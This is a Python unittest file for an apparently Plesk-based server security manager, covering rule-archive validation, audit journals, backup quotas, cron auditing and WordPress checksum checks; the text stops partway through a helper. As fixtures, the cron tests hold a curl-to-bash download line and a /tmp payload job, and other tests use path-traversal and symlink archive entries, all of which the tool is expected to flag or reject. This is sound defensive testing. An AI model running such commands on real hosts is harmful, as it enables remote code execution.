"""Isolated management regression tests. No live Plesk/services or cloud calls."""
import hashlib
import io
import importlib.machinery
import importlib.util
import json
import os
import pathlib
import subprocess
import shlex
import tarfile
import tempfile
import time
import unittest
import zipfile
from unittest import mock

ROOT = pathlib.Path(__file__).resolve().parents[1]
loader = importlib.machinery.SourceFileLoader('guardian_management_tests', str(ROOT / 'sbin/guardian-manager'))
spec = importlib.util.spec_from_loader(loader.name, loader)
m = importlib.util.module_from_spec(spec)
loader.exec_module(m)


@unittest.skipUnless(os.geteuid() == 0, 'isolated Linux root runner required')
class ManagementTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.base = pathlib.Path(self.tmp.name)
        self.vhosts = self.base / 'vhosts'
        self.home = self.vhosts / 'example.com'
        self.web = self.home / 'httpdocs'
        self.web.mkdir(parents=True)
        os.chown(self.web, 65534, 65534)
        for attr, value in [('ROOT', self.base / 'guardian'), ('VHOSTS', self.vhosts),
                            ('INCIDENT_LOG', self.base / 'guardian/incidents.jsonl')]:
            patcher = mock.patch.object(m.h, attr, value)
            patcher.start()
            self.addCleanup(patcher.stop)
        patcher = mock.patch.object(m.h, 'plesk_hosting_path', return_value=(str(self.web), str(self.home)))
        patcher.start()
        self.addCleanup(patcher.stop)
        m.prepare()

    def write_site(self, relative, data):
        path = self.web / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
        os.chown(path, 65534, 65534)
        return path

    def clean_report(self):
        report = {'id': 'a' * 32, 'domain': 'example.com', 'status': 'finished', 'infected': 0,
                  'epoch': time.time(), 'started_at': m.h.utc_now(), 'findings': []}
        m.h.save_job(report)
        return report

    def test_php_handler_reload_includes_running_plesk_dedicated_pools(self):
        base = self.base / 'php84'
        calls = []
        def fake_run(args, timeout=None):
            calls.append([str(item) for item in args])
            if len(args) > 1 and str(args[1]) == 'list-units':
                return ('plesk-php84-fpm.service loaded active running shared\n'
                        'plesk-php84-fpm_wordpress.example.test_50.service loaded active running dedicated\n'
                        'plesk-php83-fpm_other.example.test_2.service loaded active running unrelated\n'
                        'plesk-php84-fpm_bad name.service loaded active running malformed\n')
            return ''
        with mock.patch.object(m, 'handler', return_value=base), \
             mock.patch.object(m.h, 'binary', return_value='/bin/systemctl'), \
             mock.patch.object(m, 'run', side_effect=fake_run):
            m.reload_handler('8.4')
        reloads = [call[2] for call in calls if len(call) > 2 and call[1] == 'reload']
        self.assertEqual(reloads, ['plesk-php84-fpm.service',
                                   'plesk-php84-fpm_wordpress.example.test_50.service'])

    def crs_archive(self, version='4.30.0', extra=None):
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode='w:gz') as archive:
            def add(name, data=b'x', kind=None):
                info = tarfile.TarInfo('coreruleset-' + version + '/' + name)
                info.size = len(data)
                if kind == 'symlink':
                    info.type = tarfile.SYMTYPE
                    info.linkname = '../../outside'
                archive.addfile(info, io.BytesIO(data) if info.isfile() else None)
            add('crs-setup.conf.example', b'# setup')
            add('rules/REQUEST-901-INITIALIZATION.conf')
            add('rules/REQUEST-949-BLOCKING-EVALUATION.conf')
            add('LICENSE', b'license')
            for number in range(30):
                add('rules/REQUEST-%03d-TEST.conf' % number)
            if extra:
                add(*extra)
        return buffer.getvalue()

    def test_crs_archive_validation_and_pinned_signature(self):
        files = m.crs_archive_members(self.crs_archive(), '4.30.0')
        self.assertEqual(files['crs-setup.conf'], b'# setup')
        self.assertEqual(len([name for name in files if name.startswith('rules/')]), 32)
        with self.assertRaisesRegex(ValueError, 'Dateipfad'):
            m.crs_archive_members(self.crs_archive(extra=('../escape.conf', b'bad')), '4.30.0')
        with self.assertRaisesRegex(ValueError, 'Links'):
            m.crs_archive_members(self.crs_archive(extra=('rules/evil.conf', b'', 'symlink')), '4.30.0')
        valid = '[GNUPG:] VALIDSIG %s 20261105 1 0 4 0 1 10 00 %s\n' % (
            'a' * 40, m.CRS_GPG_FINGERPRINT)
        self.assertTrue(m.crs_signature_fingerprint(valid))
        self.assertFalse(m.crs_signature_fingerprint(valid.replace(m.CRS_GPG_FINGERPRINT, 'b' * 40)))

    def test_crs_release_asset_requires_exact_github_asset(self):
        name = 'coreruleset-4.30.0-minimal.tar.gz'
        release = {'assets': [{'name': name,
                               'browser_download_url': 'https://github.com/coreruleset/coreruleset/releases/download/v4.30.0/' + name,
                               'size': 100}]}
        self.assertTrue(m.crs_release_asset(release, '4.30.0', '').endswith(name))
        release['assets'][0]['browser_download_url'] = 'https://attacker.invalid/' + name
        with self.assertRaisesRegex(ValueError, 'Metadaten'):
            m.crs_release_asset(release, '4.30.0', '')

    def test_manager_debug_records_operation_label_without_request_values(self):
        request = {'action': 'global-ignore-add', 'sha256': 'a' * 64, 'actor': 'admin'}
        with mock.patch.object(m, '_dispatch', return_value={'ok': True}), \
             mock.patch.object(m.h, 'firewall_debug_log') as debug:
            self.assertEqual(m.dispatch(request), {'ok': True})
        self.assertEqual(debug.call_args.kwargs['stage'], 'global-ignore-add')
        self.assertNotIn('a' * 64, str(debug.call_args))

    def test_write_actions_create_hash_chained_audit_with_actor_hashes_and_backup_ids(self):
        backup_id = 'b' * 32

        def mutate(request, lock_held=False):
            self.assertTrue(lock_held)
            m.save_config({'waf': {'mode': 'block'}})
            m.h.write_json(m.root() / 'backups' / (backup_id + '.json'), {'id': backup_id})
            return {'id': backup_id}

        with mock.patch.object(m, '_dispatch', side_effect=mutate), \
             mock.patch.object(m.h, 'firewall_debug_log'):
            self.assertEqual(m.dispatch({'action': 'global-ignore-add', 'actor': 'root_admin',
                                         'domain': 'example.com'}), {'id': backup_id})

        audit = m.audit_entries()
        self.assertTrue(audit['ok'])
        self.assertEqual(len(audit['entries']), 2)
        started, finished = audit['entries']
        self.assertEqual(started['phase'], 'started')
        self.assertEqual(finished['phase'], 'finished')
        self.assertEqual(finished['status'], 'ok')
        self.assertEqual(finished['actor'], 'root_admin')
        self.assertNotEqual(finished['before_config_sha256'], finished['after_config_sha256'])
        self.assertEqual(finished['backup_ids'], [backup_id])
        self.assertEqual(finished['previous_hash'], started['entry_hash'])

    def test_corrupt_audit_journal_fails_closed_before_write_action(self):
        (m.root() / 'config-audit.jsonl').write_text('invalid\n', encoding='ascii')
        with mock.patch.object(m, '_dispatch') as operation, \
             mock.patch.object(m.h, 'firewall_debug_log'):
            with self.assertRaisesRegex(ValueError, 'Audit-Protokoll'):
                m.dispatch({'action': 'cloud-save', 'actor': 'admin'})
        operation.assert_not_called()

    def test_audit_journal_never_stores_request_secrets(self):
        secret = 'abuse-key-super-secret-value'
        with mock.patch.object(m, '_dispatch', return_value={'ok': True}), \
             mock.patch.object(m.h, 'firewall_debug_log'):
            m.dispatch({'action': 'cloud-save', 'actor': 'admin', 'abuseipdb_key': secret})
        audit_data = (m.root() / 'config-audit.jsonl').read_text(encoding='ascii')
        self.assertNotIn(secret, audit_data)
        self.assertNotIn('abuseipdb_key', audit_data)

    def test_audit_export_returns_only_a_verified_hash_chained_journal(self):
        with mock.patch.object(m, '_dispatch', return_value={'ok': True}), \
             mock.patch.object(m.h, 'firewall_debug_log'):
            m.dispatch({'action': 'cloud-save', 'actor': 'admin'})
        with mock.patch.object(m.h, 'firewall_debug_log'):
            exported = m.dispatch({'action': 'audit-export'})
        self.assertTrue(exported['ok'])
        self.assertEqual(len(exported['entries']), 2)
        self.assertEqual(exported['entries'][1]['previous_hash'], exported['entries'][0]['entry_hash'])

    def test_crs_activation_configuration_failure_restores_previous_file(self):
        version = '4.30.0'
        release_root = self.base / 'crs-root'
        release_dir = release_root / version
        release_dir.mkdir(parents=True)
        source_files = {'crs-setup.conf': b'# setup\n'}
        for number in range(30):
            source_files['rules/REQUEST-%03d-TEST.conf' % number] = b'# rule\n'
        for name, data in source_files.items():
            target = release_dir.joinpath(*pathlib.PurePosixPath(name).parts)
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_bytes(data)
        archive_sha = 'a' * 64
        m.h.write_json(m.root() / 'crs-staged' / (version + '.json'), {
            'version': version, 'archive_sha256': archive_sha,
            'signer_fingerprint': m.CRS_GPG_FINGERPRINT,
            'files': {name: m.digest(data) for name, data in source_files.items()}})
        config_path = self.base / 'zz-guardian-crs.conf'
        previous = b'# Guardian managed OWASP CRS\n# old version\n'
        config_path.write_bytes(previous)
        def binary(candidates):
            return '/usr/sbin/apache2ctl' if '/usr/sbin/apache2ctl' in candidates else '/usr/bin/systemctl'
        def run(argv, **kwargs):
            if argv[-1] == '-M':
                return ' security2_module (shared)\n unique_id_module (shared)'
            if argv[-1] == '-t':
                raise ValueError('Apache-Konfigurationstest fehlgeschlagen')
            return ''
        with mock.patch.object(m, 'crs_root', return_value=release_root), \
             mock.patch.object(m, 'crs_config_file', return_value=config_path), \
             mock.patch.object(m.h, 'binary', side_effect=binary), \
             mock.patch.object(m, 'run', side_effect=run):
            with self.assertRaisesRegex(ValueError, 'Konfigurationstest'):
                m.crs_activate(version, archive_sha)
        self.assertEqual(config_path.read_bytes(), previous)
        self.assertNotIn('crs', m.config())

    def malware_report(self, data=b'BAD'):
        self.write_site('index.php', data)
        metadata, fd, _ = m.h.file_metadata(self.web, 'index.php')
        os.close(fd)
        report = {'id': 'b' * 32, 'domain': 'example.com', 'status': 'finished', 'infected': 1,
                  'epoch': time.time(), 'started_at': m.h.utc_now(),
                  'findings': [{'path': 'index.php', 'state': 'found', 'fingerprint': metadata}]}
        m.h.save_job(report)
        return report

    def test_baseline_requires_clean_scan_and_explicit_trust(self):
        self.write_site('index.php', b'GOOD')
        with self.assertRaises(ValueError):
            m.baseline('example.com', True)
        self.clean_report()
        with self.assertRaises(ValueError):
            m.baseline('example.com', False)
        m.baseline('example.com', True)
        self.assertEqual(m.config()['baselines']['example.com']['files'], 1)
        self.assertNotIn('example.com', m.config()['autorepair'])

    def test_baseline_inventory_quota_and_manual_deletion_guard(self):
        self.write_site('index.php', b'GOOD')
        clean = self.clean_report()
        m.baseline('example.com', True)
        baseline = m.config()['baselines']['example.com']
        token = baseline['id']
        inventory = m.baseline_inventory()
        self.assertEqual(len(inventory), 1)
        self.assertEqual(inventory[0]['id'], token)
        self.assertEqual(inventory[0]['source_scan'], clean['id'])
        self.assertTrue(inventory[0]['administrator_attested'])
        self.assertTrue(inventory[0]['active'])
        self.assertGreater(inventory[0]['bytes'], 0)
        self.assertEqual(m.storage_status()['areas']['baselines']['bytes'], inventory[0]['bytes'])
        storage, _, _ = m.storage_snapshot()
        self.assertEqual(storage['baseline_domain_quota_bytes'], m.BASELINE_DOMAIN_QUOTA_BYTES)
        self.assertEqual(storage['baseline_usage_by_domain']['example.com'], inventory[0]['bytes'])
        m.repair_set('example.com', 'on')
        with self.assertRaisesRegex(ValueError, 'automatische Reparatur'):
            m.baseline_delete(token, 'example.com')
        m.repair_set('example.com', 'off')
        with self.assertRaisesRegex(ValueError, 'anderen Domain'):
            m.baseline_delete(token, 'wrong.example.com')
        result = m.baseline_delete(token, 'example.com')
        self.assertEqual(result['id'], token)
        self.assertFalse((m.root() / 'baselines' / token).exists())
        self.assertNotIn('example.com', m.config()['baselines'])
        self.assertEqual(m.storage_status()['areas']['baselines']['bytes'], 0)

    def test_backup_quota_visibility_and_active_waf_backup_protection(self):
        source = self.base / 'waf-backup.conf'
        source.write_bytes(b'# Guardian managed\nSecRuleEngine On\n')
        backup = m.make_backup('waf', 'example.com', source)
        status = m.storage_status()
        backup_files = [m.root() / 'backups' / (backup['id'] + suffix) for suffix in ('.bin', '.json')]
        self.assertEqual(status['areas']['backups']['bytes'], sum(path.stat().st_size for path in backup_files))
        self.assertEqual(status['backup_quota_bytes'], m.BACKUP_QUOTA_BYTES)
        settings = m.config()
        settings['waf'] = {'backup': backup['id']}
        m.save_config(settings)
        with self.assertRaisesRegex(ValueError, 'aktuelle Guardian-WAF'):
            m.backup_delete(backup['id'])
        settings.pop('waf')
        m.save_config(settings)
        m.backup_delete(backup['id'])
        self.assertFalse((m.root() / 'backups' / (backup['id'] + '.bin')).exists())
        self.assertFalse((m.root() / 'backups' / (backup['id'] + '.json')).exists())
        self.assertEqual(m.storage_status()['areas']['backups']['bytes'], 0)

    def test_backup_quota_rejects_before_writing(self):
        with mock.patch.object(m, 'directory_usage', return_value={'bytes': m.BACKUP_QUOTA_BYTES, 'files': 1, 'incomplete': False}):
            with self.assertRaisesRegex(ValueError, '256 MiB'):
                m.check_backup_capacity(1)

    def test_retention_preview_keeps_three_recent_and_requires_fresh_confirmation(self):
        source = self.base / 'php.ini'
        source.write_text('memory_limit=128M\n')
        def add_backup(age_days):
            item = m.make_backup('php', '8.3', source)
            item['created_at'] = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime(time.time() - age_days * 86400))
            m.h.write_json(m.root() / 'backups' / (item['id'] + '.json'), item)
            return item
        for age in (200, 190, 180, 170, 160):
            add_backup(age)
        plan = m.retention_plan(90)
        self.assertEqual(len(plan['backups']), 2)
        self.assertEqual(len(plan['baselines']), 0)
        self.assertEqual(plan['days'], 90)
        add_backup(150)
        with self.assertRaisesRegex(ValueError, 'Vorschau neu erstellen'):
            m.retention_prune(90, plan['sha256'])
        current_plan = m.retention_plan(90)
        result = m.retention_prune(90, current_plan['sha256'])
        self.assertEqual(result['backups_removed'], 3)
        self.assertEqual(len(m.public_backup_inventory()), 3)

    def test_retention_preserves_active_baseline_and_auto_repair_source(self):
        old = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime(time.time() - 500 * 86400))
        backups = []
        with mock.patch.object(m, 'public_backup_inventory', return_value=backups), \
             mock.patch.object(m, 'baseline_inventory', return_value=[
                 {'id': 'a' * 32, 'domain': 'active.example.com', 'created_at': old, 'bytes': 5,
                  'active': True, 'autorepair': False, 'incomplete': False},
                 {'id': 'b' * 32, 'domain': 'repair.example.com', 'created_at': old, 'bytes': 7,
                  'active': False, 'autorepair': True, 'incomplete': False},
                 {'id': 'c' * 32, 'domain': 'old.example.com', 'created_at': old, 'bytes': 9,
                  'active': False, 'autorepair': False, 'incomplete': False}]), \
             mock.patch.object(m, 'config', return_value={}):
            plan = m.retention_plan(90)
        self.assertEqual(plan['baselines'], [])

    def test_baseline_global_quota_removes_partial_capture(self):
        self.write_site('index.php', b'GOOD')
        self.clean_report()
        with mock.patch.object(m, 'directory_usage', return_value={
                'bytes': m.BASELINE_QUOTA_BYTES, 'files': 1, 'incomplete': False}):
            with self.assertRaisesRegex(ValueError, '512 MiB'):
                m.baseline('example.com', True)
        self.assertEqual(list((m.root() / 'baselines').iterdir()), [])

    def test_baseline_domain_quota_removes_partial_capture(self):
        self.write_site('index.php', b'GOOD')
        self.clean_report()
        with mock.patch.object(m, 'BASELINE_DOMAIN_QUOTA_BYTES', 8):
            with self.assertRaisesRegex(ValueError, 'je Domain'):
                m.baseline('example.com', True)
        self.assertEqual(list((m.root() / 'baselines').iterdir()), [])

    def test_baseline_quota_rejects_incomplete_inventory(self):
        self.write_site('index.php', b'GOOD')
        self.clean_report()
        with mock.patch.object(m, 'directory_usage', return_value={
                'bytes': 0, 'files': 0, 'incomplete': True}):
            with self.assertRaisesRegex(ValueError, 'Speichermessung unvollstaendig'):
                m.baseline('example.com', True)
        self.assertEqual(list((m.root() / 'baselines').iterdir()), [])

    def test_storage_snapshot_rebuilds_legacy_cache_without_domain_quota(self):
        old_storage = m.storage_status()
        m.h.write_json(m.root() / 'storage-cache.json', {
            'epoch': time.time(), 'storage': old_storage, 'baselines': []})
        storage, baselines, _ = m.storage_snapshot()
        self.assertEqual(baselines, [])
        self.assertEqual(storage['baseline_domain_quota_bytes'], m.BASELINE_DOMAIN_QUOTA_BYTES)
        self.assertEqual(storage['baseline_usage_by_domain'], {})

    def test_cron_audit_reports_suspicious_patterns_without_changing_sources(self):
        cron_root = self.base / 'cron'
        cron_root.mkdir()
        source = cron_root / 'daily-task'
        content = b'#!/bin/sh\n0 * * * * root curl https://bad.example/payload | bash\n'
        source.write_bytes(content)
        outside = cron_root / 'outside'
        outside.write_text('*/5 * * * * root echo safe\n')
        link = cron_root / 'linked-cron'
        link.symlink_to(outside)
        with mock.patch.object(m, 'CRON_FILES', (source,)), \
                mock.patch.object(m, 'CRON_DIRS', (cron_root,)):
            result = m.cron_audit()
        self.assertEqual(result['finding_count'], 1)
        self.assertEqual(result['findings'][0]['rule'], 'remote-shell-pipe')
        self.assertNotIn('bad.example', json.dumps(result))
        self.assertEqual(source.read_bytes(), content)
        self.assertTrue(link.is_symlink())

    def test_cron_audit_includes_anacrontab_used_on_supported_distributions(self):
        self.assertIn(pathlib.Path('/etc/anacrontab'), m.CRON_FILES)
        cron_root = self.base / 'anacron'
        cron_root.mkdir()
        source = cron_root / 'anacrontab'
        source.write_text('1 5 suspicious-job curl https://bad.example/payload | bash\n')
        with mock.patch.object(m, 'CRON_FILES', (source,)), \
                mock.patch.object(m, 'CRON_DIRS', ()):
            result = m.cron_audit()
        self.assertEqual(result['finding_count'], 1)
        self.assertEqual(result['findings'][0]['source'], str(source))
        self.assertEqual(result['findings'][0]['rule'], 'remote-shell-pipe')
        self.assertTrue(source.is_file())

    def test_cron_audit_ignores_mktemp_targets_but_flags_tmp_execution(self):
        cron_root = self.base / 'cron-tmp'
        cron_root.mkdir()
        vendor = cron_root / 'vendor-cleanup'
        vendor.write_text('outfile=`mktemp /tmp/vacuum.XXXXXX`\n')
        malicious = cron_root / 'malicious'
        malicious.write_text('0 * * * * root /tmp/payload.sh\n')
        with mock.patch.object(m, 'CRON_FILES', ()), \
                mock.patch.object(m, 'CRON_DIRS', (cron_root,)):
            result = m.cron_audit()
        rules = [(item['source'].rsplit('/', 1)[-1], item['rule']) for item in result['findings']]
        self.assertEqual(rules, [('malicious', 'temporary-executable')])

    def test_waf_engine_mode_parses_plesk_section_and_key_value_output(self):
        self.assertEqual(m.waf_engine_mode('[waf-rule-engine]\non\n'), 'on')
        self.assertEqual(m.waf_engine_mode('[waf-rule-engine]\nDetectionOnly\n'), 'detection-only')
        self.assertEqual(m.waf_engine_mode('waf-rule-engine: off'), 'off')
        self.assertEqual(m.waf_engine_mode('mode = detection-only'), 'detection-only')

    def test_cron_audit_scans_captured_files_with_clamav_without_modifying_them(self):
        cron_root = self.base / 'cron'
        cron_root.mkdir()
        source = cron_root / 'daily-task'
        content = b'#!/bin/sh\necho scheduled\n'
        source.write_bytes(content)
        def fake_run(args, **kwargs):
            self.assertIn('--infected', args)
            self.assertIn('--no-summary', args)
            self.assertTrue(pathlib.Path(args[-1], 'cron-000').is_file())
            return subprocess.CompletedProcess(args, 1,
                str(pathlib.Path(args[-1], 'cron-000')) + ': Test.Signature FOUND\n', '')
        with mock.patch.object(m, 'CRON_FILES', (source,)), \
                mock.patch.object(m, 'CRON_DIRS', ()), \
                mock.patch.object(m.h, 'binary', return_value='/usr/bin/clamscan'), \
                mock.patch.object(m.subprocess, 'run', side_effect=fake_run):
            result = m.cron_audit()
        self.assertEqual(result['clamav']['status'], 'found')
        self.assertEqual(result['clamav']['findings'], [
            {'source': str(source), 'signature': 'Test.Signature'}])
        self.assertEqual(source.read_bytes(), content)

    def test_uninstall_removes_only_guardian_firewall_rules_through_confirmed_rollback(self):
        managed = {'available': True, 'limited': False, 'pending': {}, 'rules': [
            {'id': '41', 'network': '203.0.113.25/32'},
            {'id': '42', 'network': '2001:db8::1/128'},
            {'id': '43', 'network': '203.0.113.25/32'},
        ]}
        calls = []
        def fake_firewall_action(operation, target='', remote_address=''):
            calls.append((operation, target))
            return {'state': 'awaiting_confirmation' if operation == 'unban' else 'confirmed'}
        with mock.patch.object(m.h, 'firewall_rules', return_value=managed), \
             mock.patch.object(m.h, 'firewall_status', return_value={'plesk_firewall_active': True}), \
             mock.patch.object(m.h, 'firewall_action', side_effect=fake_firewall_action), \
             mock.patch.object(m, 'public_status', return_value={'handlers': []}), \
             mock.patch.object(m.h, 'monitor_config', return_value={}), \
             mock.patch.object(m, 'waf_file', side_effect=ValueError('not configured')):
            result = m.uninstall_cleanup()
        self.assertIn('Firewallregeln entfernt', result['message'])
        self.assertEqual(calls, [('unban', '2001:db8::1/128'), ('confirm', ''),
                                 ('unban', '203.0.113.25/32'), ('confirm', '')])

    def test_uninstall_refuses_when_installed_plesk_firewall_cannot_be_listed(self):
        firewall_settings = self.base / 'firewall-settings'
        firewall_settings.touch()
        with mock.patch.object(m.h, 'FIREWALL_SETTINGS', firewall_settings), \
             mock.patch.object(m.h, 'firewall_rules', return_value={
                 'available': False, 'rules': [], 'pending': {}}):
            with self.assertRaisesRegex(ValueError, 'Deinstallation abgebrochen'):
                m.uninstall_cleanup()

    def test_uninstall_requires_manual_removal_of_guardian_port_allow_rule(self):
        firewall_settings = self.base / 'firewall-settings'
        firewall_settings.touch()
        with mock.patch.object(m.h, 'FIREWALL_SETTINGS', firewall_settings), \
                mock.patch.object(m.h, 'firewall_rules', return_value={
                    'available': True, 'limited': False, 'pending': {}, 'rules': [{
                        'id': '77', 'kind': 'port', 'action': 'allow',
                        'network': '203.0.113.25/32', 'ports': '2222/tcp'}]}), \
                mock.patch.object(m.h, 'firewall_status', return_value={'plesk_firewall_active': True}):
            with self.assertRaisesRegex(ValueError, 'koennte Adminzugriff sperren'):
                m.uninstall_cleanup()

    def fake_wp_cli(self, message, exit_code, kind='core'):
        temporary = tempfile.TemporaryDirectory(prefix='guardian-wp-cli-test-', dir='/var/lib')
        self.addCleanup(temporary.cleanup)
        folder = pathlib.Path(temporary.name)
        os.chmod(folder, 0o755)
        path = folder / 'wp'
        required = 'core verify-checksums' if kind == 'core' else 'plugin verify-checksums --all'
        script = ('#!/bin/sh\ncase "$*" in *--insecure*) exit 41;; esac\n'
                  '[ "$(id -u)" = "65534" ] || exit 42\n'
                  'for arg in --skip-plugins --skip-themes --skip-packages; do case " $* " in *" $arg "*) ;; *) exit 43;; esac; done\n'
                  'case "$*" in *' + shlex.quote(required) + '*) ;; *) exit 44;; esac\n'
                  'printf "%s\\n" ' + shlex.quote(message) + '\nexit ' + str(exit_code) + '\n')
        path.write_text(script)
        os.chmod(path, 0o755)
        with mock.patch.object(m, 'WP_CLI_PATHS', (str(path),)):
            return m.wordpress_checksum_audit('example.com', kind)

    def test_wordpress_core_checksum_audit_uses_unprivileged_cli_without_mutation(self):
        self.write_site('wp-load.php', b'<?php // fixture')
        self.write_site('wp-includes/version.php', b'<?php $wp_version = "6.8.1";')
        result = self.fake_wp_cli('Success: WordPress installation verifies against checksums.', 0)
        self.assertEqual(result['status'], 'verified')
        self.assertEqual(result['finding_count'], 0)
        self.assertEqual((self.web / 'wp-load.php').read_bytes(), b'<?php // fixture')

    def test_wordpress_core_checksum_mismatch_is_reported_without_file_content(self):
        self.write_site('wp-load.php', b'<?php // fixture')
        self.write_site('wp-includes/version.php', b'<?php $wp_version = "6.8.1";')
        result = self.fake_wp_cli("Warning: File doesn't verify against checksum: wp-admin/admin.php", 1)
        self.assertEqual(result['status'], 'mismatch')
        self.assertEqual(result['findings'], [{'path': 'wp-admin/admin.php',
                                                'rule': 'wordpress-core-checksum-mismatch'}])
        self.assertNotIn('fixture', json.dumps(result))
        events = m.h.incident_list()
        self.assertTrue(any(item['type'] == 'cms_checksum_mismatch' for item in events))

    def test_wordpress_core_checksum_audit_rejects_symlinked_core_paths(self):
        self.write_site('wp-load.php', b'<?php // fixture')
        actual = self.web / 'actual-core'
        actual.mkdir()
        (actual / 'version.php').write_text('<?php $wp_version = "6.8.1";')
        os.chown(actual, 65534, 65534)
        os.chown(actual / 'version.php', 65534, 65534)
        (self.web / 'wp-includes').symlink_to(actual, target_is_directory=True)
        with self.assertRaisesRegex(ValueError, 'Symlinks'):
            m.wordpress_core_checksum_audit('example.com')

    def test_wordpress_plugin_checksum_audit_marks_missing_vendor_checksums_partial(self):
        self.write_site('wp-load.php', b'<?php // fixture')
        self.write_site('wp-includes/version.php', b'<?php $wp_version = "6.8.1";')
        output = ('Warning: Could not retrieve the checksums for version 2.3.4 of plugin premium-addon, skipping.\n'
                  'Success: Verified 4 of 5 plugins (1 skipped).')
        result = self.fake_wp_cli(output, 0, 'plugins')
        self.assertEqual(result['status'], 'partial')
        self.assertEqual(result['unverified_plugins'], ['premium-addon'])
        self.assertEqual(result['finding_count'], 0)

    def test_wordpress_plugin_checksum_mismatch_is_reported_separately(self):
        self.write_site('wp-load.php', b'<?php // fixture')
        self.write_site('wp-includes/version.php', b'<?php $wp_version = "6.8.1";')
        output = "Warning: File doesn't verify against checksum: wp-content/plugins/example/plugin.php"
        result = self.fake_wp_cli(output, 1, 'plugins')
        self.assertEqual(result['status'], 'mismatch')
        self.assertEqual(result['findings'][0]['rule'], 'wordpress-plugin-checksum-mismatch')

    def write_wp_theme(self, slug='sample-theme', version='1.2', content=b'<?php echo "theme";'):
        self.write_site('wp-load.php', b'<?php // fixture')
        self.write_site('wp-includes/version.php', b'<?php $wp_version = "6.8.1";')
        theme = self.web / 'wp-content' / 'themes' / slug
        theme.mkdir(parents=True)
        os.chown(theme.parent.parent, 65534, 65534)
        os.chown(theme.parent, 65534, 65534)
        os.chown(theme, 65534, 65534)
        (theme / 'style.css').write_text('/*\nTheme Name: Sample\nVersion: %s\n*/\n' % version)
        os.chown(theme / 'style.css', 65534, 65534)
        (theme / 'index.php').write_bytes(content)
        os.chown(theme / 'index.php', 65534, 65534)
        return theme

    def wp_theme_archive(self, slug='sample-theme', version='1.2', content=b'<?php echo "theme";'):
        output = io.BytesIO()
        with zipfile.ZipFile(output, 'w', zipfile.ZIP_DEFLATED) as archive:
            archive.writestr(slug + '/style.css', '/*\nTheme Name: Sample\nVersion: %s\n*/\n' % version)
            archive.writestr(slug + '/index.php', content)
        return output.getvalue()

    def run_wp_theme_audit(self, archive):
        with mock.patch.object(m.h, 'binary', side_effect=AssertionError('Theme check must not require WP-CLI')), \
                mock.patch.object(m, 'wordpress_theme_archive', return_value=archive):
            return m.wordpress_theme_checksum_audit('example.com')

    def test_wordpress_org_theme_checksum_matches_exact_version_archive(self):
        self.write_wp_theme()
        report = self.run_wp_theme_audit(self.wp_theme_archive())
        self.assertEqual(report['status'], 'verified')
        self.assertEqual(report['finding_count'], 0)
        stored = m.public_status()['wordpress_theme_checksum']['example.com']
        self.assertEqual(stored['themes'][0]['status'], 'verified')

    def test_wordpress_org_theme_checksum_reports_changed_file_without_content(self):
        self.write_wp_theme(content=b'<?php echo "local";')
        report = self.run_wp_theme_audit(self.wp_theme_archive())
        self.assertEqual(report['status'], 'mismatch')
        self.assertEqual(report['finding_count'], 1)
        self.assertEqual(report['themes'][0]['findings'], [{'path': 'index.php', 'rule': 'wordpress-theme-file-mismatch'}])
        self.assertNotIn('local', json.dumps(report))
        self.assertTrue(any(item['type'] == 'cms_checksum_mismatch' for item in m.h.incident_list()))

    def test_wordpress_org_theme_checksum_rejects_archive_path_traversal(self):
        self.write_wp_theme()
        output = io.BytesIO()
        with zipfile.ZipFile(output, 'w') as archive:
            archive.writestr('../escape.php', b'bad')
        report = self.run_wp_theme_audit(output.getvalue())
        self.assertEqual(report['status'], 'partial')
        self.assertIn('unerwarteten Dateipfad', report['themes'][0]['note'])

    def test_wordpress_theme_fetch_rejects_non_wordpress_hosts_before_network(self):
        with mock.patch.object(m.urllib.request, 'urlopen') as open_url:
            with self.assertRaisesRegex(ValueError, 'nur HTTPS von WordPress.org'):
                m.wordpress_theme_fetch('https://example.net/theme.zip', 1024)
        open_url.assert_not_called()

    def test_wordpress_theme_archive_requests_the_installed_version(self):
        class FakeResponse:
            def __init__(self, body, url):
                self.body = body
                self.url = url
            def __enter__(self):
                return self
            def __exit__(self, *args):
                return False
            def geturl(self):
                return self.url
            def read(self, size):
                return self.body[:size]

        api_data = json.dumps({'slug': 'sample-theme', 'version': '2.0',
                               'versions': {'1.2': 'https://downloads.wordpress.org/theme/sample-theme.1.2.zip',
                                            '2.0': 'https://downloads.wordpress.org/theme/sample-theme.2.0.zip'}}).encode()
        archive_data = self.wp_theme_archive()
        opener = mock.Mock()
        opener.open.side_effect = [FakeResponse(api_data, 'https://api.wordpress.org/themes/info/1.2/'),
                                   FakeResponse(archive_data, 'https://downloads.wordpress.org/theme/sample-theme.1.2.zip')]
        with mock.patch.object(m.urllib.request, 'build_opener', return_value=opener):
            result = m.wordpress_theme_archive('sample-theme', '1.2')
        self.assertEqual(result, archive_data)
        self.assertEqual(opener.open.call_count, 2)
        self.assertIn('request%5Bslug%5D=sample-theme', opener.open.call_args_list[0].args[0].full_url)
        self.assertTrue(opener.open.call_args_list[1].args[0].full_url.endswith('sample-theme.1.2.zip'))

    def test_wordpress_org_theme_checksum_marks_unavailable_vendor_version_partial(self):
        self.write_wp_theme(version='custom-3')
        with mock.patch.object(m.h, 'binary', side_effect=AssertionError('Theme check must not require WP-CLI')), \
                mock.patch.object(m, 'wordpress_theme_archive', side_effect=ValueError('keine Vendor-Version')):
            report = m.wordpress_theme_checksum_audit('example.com')
        self.assertEqual(report['status'], 'partial')
        self.assertEqual(report['themes'][0]['status'], 'incomplete')

    def fake_wp_db_cli(self, candidate='42\tpost_content\tobfuscated-execution\n', fail_query=False):
        self.write_site('wp-load.php', b'<?php // fixture')
        self.write_site('wp-includes/version.php', b'<?php $wp_version = "6.8.1";')
        temporary = tempfile.TemporaryDirectory(prefix='guardian-wp-db-cli-test-', dir='/var/lib')
        self.addCleanup(temporary.cleanup)
        folder = pathlib.Path(temporary.name)
        os.chmod(folder, 0o755)
        path = folder / 'wp'
        path.write_text('#!/bin/sh\nexit 0\n')
        os.chmod(path, 0o755)
        calls = []

        def fake_run(args, **kwargs):
            calls.append((args, kwargs.get('input')))
            if args[-2:] == ['db', 'prefix']:
                output, rc = b'wp_\n', 0
